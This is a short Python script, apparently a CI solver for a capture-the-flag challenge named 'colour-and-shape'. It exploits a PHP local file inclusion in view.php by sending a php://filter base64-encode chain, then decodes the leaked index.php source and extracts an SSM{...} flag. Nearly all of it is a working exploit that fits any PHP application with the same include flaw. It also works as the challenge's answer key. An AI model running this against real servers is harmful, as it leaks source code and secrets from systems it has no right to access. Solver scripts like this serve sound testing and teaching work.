#!/usr/bin/env python3
# CI solver for colour-and-shape (PHP LFI). view.php does require_once($_GET['p']),
# so a php://filter base64 chain leaks index.php's source, which holds the flag.
import base64
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://localhost"
url = TARGET.rstrip("/") + "/img/gallery/view.php"
p = "php://filter/convert.base64-encode/resource=/var/www/html/index.php"
body = requests.get(url, params={"p": p}, timeout=30).content

src = body
for chunk in re.findall(rb"[A-Za-z0-9+/=]{40,}", body):
    try:
        src = base64.b64decode(chunk)
        break
    except Exception:
        pass
m = re.search(rb"SSM\{[^}]*\}", src) or re.search(rb"SSM\{[^}]*\}", body)
if m:
    print(m.group().decode())
